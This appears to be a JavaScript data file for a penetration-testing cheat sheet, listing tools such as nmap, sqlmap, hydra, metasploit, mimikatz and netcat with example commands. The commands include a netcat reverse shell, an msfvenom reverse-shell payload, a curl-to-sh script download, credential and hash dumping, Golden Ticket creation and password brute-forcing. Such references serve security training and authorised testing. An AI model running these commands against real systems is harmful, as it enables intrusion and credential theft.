export const tools = [
  {
    name: "nmap",
    category: "Reconnaissance",
    description: "Network mapper for host discovery, port scanning, and service/OS detection.",
    commands: [
      { cmd: "nmap -sV -sC -oN scan.txt <target>", desc: "Default scripts + version detection, save output" },
      { cmd: "nmap -p- --min-rate 5000 <target>", desc: "Full port scan (all 65535 ports), fast" },
      { cmd: "nmap -A -T4 <target>", desc: "Aggressive scan: OS, version, scripts, traceroute" },
      { cmd: "nmap -sU -p 53,161,500 <target>", desc: "UDP scan on common ports" },
      { cmd: "nmap --script vuln <target>", desc: "Run vulnerability detection scripts" },
    ]
  },
  {
    name: "gobuster",
    category: "Reconnaissance",
    description: "Directory/file and DNS subdomain brute-forcer written in Go.",
    commands: [
      { cmd: "gobuster dir -u http://<target> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt", desc: "Directory brute force" },
      { cmd: "gobuster dir -u http://<target> -w wordlist.txt -x php,html,txt", desc: "Brute force with file extensions" },
      { cmd: "gobuster dns -d <domain> -w subdomains.txt", desc: "DNS subdomain enumeration" },
      { cmd: "gobuster dir -u http://<target> -w wordlist.txt -t 50 -o results.txt", desc: "50 threads, save output" },
    ]
  },
  {
    name: "nikto",
    category: "Web Exploitation",
    description: "Web server scanner that detects dangerous files, outdated software, and misconfigurations.",
    commands: [
      { cmd: "nikto -h http://<target>", desc: "Basic scan against a web server" },
      { cmd: "nikto -h http://<target> -o report.html -Format html", desc: "Scan and save HTML report" },
      { cmd: "nikto -h http://<target> -ssl", desc: "Scan HTTPS target" },
      { cmd: "nikto -h http://<target> -Tuning 9", desc: "SQL injection focused scan" },
    ]
  },
  {
    name: "sqlmap",
    category: "Web Exploitation",
    description: "Automated SQL injection and database takeover tool.",
    commands: [
      { cmd: "sqlmap -u 'http://<target>/page?id=1' --dbs", desc: "Enumerate databases" },
      { cmd: "sqlmap -u 'http://<target>/page?id=1' -D dbname --tables", desc: "Enumerate tables in a database" },
      { cmd: "sqlmap -u 'http://<target>/page?id=1' -D dbname -T users --dump", desc: "Dump users table" },
      { cmd: "sqlmap -r request.txt --level=5 --risk=3", desc: "Test from saved Burp request, max level/risk" },
      { cmd: "sqlmap -u 'http://<target>' --forms --crawl=3", desc: "Auto-crawl and test all forms" },
    ]
  },
  {
    name: "burpsuite",
    category: "Web Exploitation",
    description: "Integrated platform for web application security testing (proxy, scanner, intruder, repeater).",
    commands: [
      { cmd: "burpsuite &", desc: "Launch Burp Suite in background" },
      { cmd: "# Proxy: 127.0.0.1:8080 — configure browser to use it", desc: "Set browser proxy to intercept traffic" },
      { cmd: "# Repeater: Ctrl+R to send request, modify and resend", desc: "Manually replay and tweak requests" },
      { cmd: "# Intruder: mark payload positions with §, load wordlist, attack", desc: "Brute force parameters" },
      { cmd: "# Scanner (Pro): right-click request → Scan", desc: "Automated vulnerability scan" },
    ]
  },
  {
    name: "hydra",
    category: "Password Attacks",
    description: "Fast and flexible online password brute-forcing tool supporting 50+ protocols.",
    commands: [
      { cmd: "hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://<target>", desc: "SSH brute force" },
      { cmd: "hydra -l admin -P rockyou.txt http-post-form '/login:user=^USER^&pass=^PASS^:F=incorrect'", desc: "HTTP form brute force" },
      { cmd: "hydra -L users.txt -P passwords.txt ftp://<target>", desc: "FTP brute force with user list" },
      { cmd: "hydra -l admin -P rockyou.txt rdp://<target>", desc: "RDP brute force" },
      { cmd: "hydra -C credentials.txt <target> ssh", desc: "Use colon-separated credential list" },
    ]
  },
  {
    name: "hashcat",
    category: "Password Attacks",
    description: "World's fastest CPU/GPU-based password recovery tool supporting 300+ hash types.",
    commands: [
      { cmd: "hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt", desc: "Crack MD5 hashes with wordlist" },
      { cmd: "hashcat -m 1000 ntlm.txt rockyou.txt", desc: "Crack NTLM hashes (Windows)" },
      { cmd: "hashcat -m 1800 sha512crypt.txt rockyou.txt", desc: "Crack SHA-512 Linux shadow hashes" },
      { cmd: "hashcat -m 0 hash.txt rockyou.txt -r rules/best64.rule", desc: "Wordlist + rules mutation" },
      { cmd: "hashcat -m 0 hash.txt -a 3 ?a?a?a?a?a?a", desc: "Brute force 6-char all-charset mask" },
    ]
  },
  {
    name: "john",
    category: "Password Attacks",
    description: "John the Ripper — classic offline password cracker supporting many hash types.",
    commands: [
      { cmd: "john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt", desc: "Wordlist attack" },
      { cmd: "john --format=NT hash.txt --wordlist=rockyou.txt", desc: "Crack NTLM (Windows) hashes" },
      { cmd: "john --show hash.txt", desc: "Show cracked passwords" },
      { cmd: "unshadow /etc/passwd /etc/shadow > combined.txt && john combined.txt", desc: "Crack Linux shadow passwords" },
      { cmd: "zip2john file.zip > zip.hash && john zip.hash", desc: "Crack ZIP password" },
    ]
  },
  {
    name: "aircrack-ng",
    category: "Wireless",
    description: "Suite for 802.11 WEP/WPA/WPA2 network auditing: capture, crack, inject, monitor.",
    commands: [
      { cmd: "airmon-ng start wlan0", desc: "Enable monitor mode on wlan0" },
      { cmd: "airodump-ng wlan0mon", desc: "Capture nearby networks and clients" },
      { cmd: "airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon", desc: "Capture handshake on channel 6" },
      { cmd: "aireplay-ng -0 10 -a AA:BB:CC:DD:EE:FF wlan0mon", desc: "Deauth attack to force handshake" },
      { cmd: "aircrack-ng -w rockyou.txt capture-01.cap", desc: "Crack WPA2 handshake with wordlist" },
    ]
  },
  {
    name: "metasploit",
    category: "Exploitation",
    description: "The world's most widely used penetration testing framework with hundreds of exploits and payloads.",
    commands: [
      { cmd: "msfconsole", desc: "Launch Metasploit console" },
      { cmd: "search type:exploit name:eternalblue", desc: "Search for EternalBlue exploits" },
      { cmd: "use exploit/windows/smb/ms17_010_eternalblue", desc: "Select an exploit module" },
      { cmd: "set RHOSTS <target>; set LHOST <your-ip>; run", desc: "Set options and run the exploit" },
      { cmd: "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f exe > shell.exe", desc: "Generate reverse shell payload" },
    ]
  },
  {
    name: "searchsploit",
    category: "Exploitation",
    description: "Command-line search tool for Exploit-DB — find exploits and shellcode offline.",
    commands: [
      { cmd: "searchsploit apache 2.4", desc: "Search exploits for Apache 2.4" },
      { cmd: "searchsploit -x 42341", desc: "Examine exploit #42341 in terminal" },
      { cmd: "searchsploit -m 42341", desc: "Copy exploit to current directory" },
      { cmd: "searchsploit --cve 2021-44228", desc: "Search by CVE number (Log4Shell)" },
      { cmd: "searchsploit -u", desc: "Update the Exploit-DB database" },
    ]
  },
  {
    name: "netcat",
    category: "Exploitation",
    description: "The 'Swiss army knife' of networking — port scanning, file transfer, bind/reverse shells.",
    commands: [
      { cmd: "nc -lvnp 4444", desc: "Listen for incoming reverse shell" },
      { cmd: "nc <target> 4444 -e /bin/bash", desc: "Send reverse shell to attacker" },
      { cmd: "nc -zv <target> 1-1000", desc: "Port scan range 1-1000" },
      { cmd: "nc <target> 80", desc: "Banner grab / manual HTTP request" },
      { cmd: "nc -lvnp 9999 > received.txt  # receiver\nnc <ip> 9999 < file.txt  # sender", desc: "Transfer file over netcat" },
    ]
  },
  {
    name: "wireshark",
    category: "Reconnaissance",
    description: "GUI network protocol analyzer — capture and inspect packets in real time.",
    commands: [
      { cmd: "wireshark &", desc: "Launch Wireshark GUI" },
      { cmd: "tshark -i eth0 -w capture.pcap", desc: "Capture on eth0, save to file (CLI)" },
      { cmd: "tshark -r capture.pcap -Y 'http.request'", desc: "Filter HTTP requests from capture" },
      { cmd: "tshark -r capture.pcap -Y 'ftp' -T fields -e ftp.request.arg", desc: "Extract FTP credentials" },
      { cmd: "# Filter: tcp.port==80 && ip.addr==192.168.1.1", desc: "Wireshark display filter example" },
    ]
  },
  {
    name: "dirb",
    category: "Reconnaissance",
    description: "Web content scanner that brute-forces hidden directories and files on web servers.",
    commands: [
      { cmd: "dirb http://<target>", desc: "Scan with default wordlist" },
      { cmd: "dirb http://<target> /usr/share/wordlists/dirb/big.txt", desc: "Scan with big wordlist" },
      { cmd: "dirb http://<target> -X .php,.html,.txt", desc: "Scan for specific extensions" },
      { cmd: "dirb http://<target> -o results.txt", desc: "Save results to file" },
    ]
  },
  {
    name: "wfuzz",
    category: "Web Exploitation",
    description: "Web application fuzzer for finding hidden resources, parameters, and vulnerabilities.",
    commands: [
      { cmd: "wfuzz -w wordlist.txt http://<target>/FUZZ", desc: "Fuzz directories" },
      { cmd: "wfuzz -w wordlist.txt -u 'http://<target>/page.php?id=FUZZ' --hc 404", desc: "Fuzz parameter, hide 404s" },
      { cmd: "wfuzz -w users.txt -w passwords.txt --sc 200 -d 'user=FUZZ&pass=FUZ2Z' http://<target>/login", desc: "Credential brute force" },
      { cmd: "wfuzz -H 'Host: FUZZ.<domain>' -w subdomains.txt http://<target>", desc: "Virtual host / subdomain fuzzing" },
    ]
  },
  {
    name: "crackmapexec",
    category: "Post-Exploitation",
    description: "Swiss army knife for pentesting Windows/AD environments — SMB, WinRM, MSSQL and more.",
    commands: [
      { cmd: "crackmapexec smb <target> -u admin -p password", desc: "SMB login check" },
      { cmd: "crackmapexec smb 192.168.1.0/24 -u admin -p password --shares", desc: "Enumerate SMB shares across subnet" },
      { cmd: "crackmapexec winrm <target> -u admin -p password -x 'whoami'", desc: "Execute command via WinRM" },
      { cmd: "crackmapexec smb <target> -u admin -p password --sam", desc: "Dump SAM hashes" },
      { cmd: "crackmapexec smb <target> -u admin -H <ntlm-hash>", desc: "Pass-the-hash authentication" },
    ]
  },
  {
    name: "mimikatz",
    category: "Post-Exploitation",
    description: "Windows credential extraction tool — dumps passwords, hashes, Kerberos tickets from memory.",
    commands: [
      { cmd: "privilege::debug", desc: "Enable debug privilege (required)" },
      { cmd: "sekurlsa::logonpasswords", desc: "Dump plaintext passwords and NTLM hashes from LSASS" },
      { cmd: "lsadump::sam", desc: "Dump SAM database hashes" },
      { cmd: "sekurlsa::tickets /export", desc: "Export Kerberos tickets" },
      { cmd: "kerberos::golden /user:admin /domain:<dom> /sid:<SID> /krbtgt:<hash> /ptt", desc: "Create Golden Ticket and pass-the-ticket" },
    ]
  },
  {
    name: "enum4linux",
    category: "Reconnaissance",
    description: "Enumerate Windows and Samba systems: users, shares, groups, password policies via SMB/LDAP.",
    commands: [
      { cmd: "enum4linux -a <target>", desc: "Full enumeration (all checks)" },
      { cmd: "enum4linux -U <target>", desc: "Enumerate users" },
      { cmd: "enum4linux -S <target>", desc: "Enumerate shares" },
      { cmd: "enum4linux -P <target>", desc: "Get password policy" },
      { cmd: "enum4linux -G <target>", desc: "Enumerate groups" },
    ]
  },
  {
    name: "responder",
    category: "Post-Exploitation",
    description: "LLMNR/NBT-NS/MDNS poisoner that captures NTLMv2 hashes for offline cracking.",
    commands: [
      { cmd: "responder -I eth0 -rdwv", desc: "Start Responder on eth0 (capture mode)" },
      { cmd: "responder -I eth0 -A", desc: "Analyze mode — don't poison, just observe" },
      { cmd: "# Captured hashes saved to: /usr/share/responder/logs/", desc: "Where captured hashes are stored" },
      { cmd: "hashcat -m 5600 captured.txt rockyou.txt", desc: "Crack captured NTLMv2 hashes" },
    ]
  },
  {
    name: "linpeas",
    category: "Post-Exploitation",
    description: "Linux Privilege Escalation Awesome Script — automated local enumeration for privesc paths.",
    commands: [
      { cmd: "curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh", desc: "Download and run directly" },
      { cmd: "wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh", desc: "Download, chmod, run" },
      { cmd: "./linpeas.sh -a 2>&1 | tee linpeas_output.txt", desc: "Run all checks, save output" },
      { cmd: "./linpeas.sh | grep -A5 '95%\\|99%'", desc: "Show only high-probability findings" },
    ]
  },
]

export const categories = [...new Set(tools.map(t => t.category))]
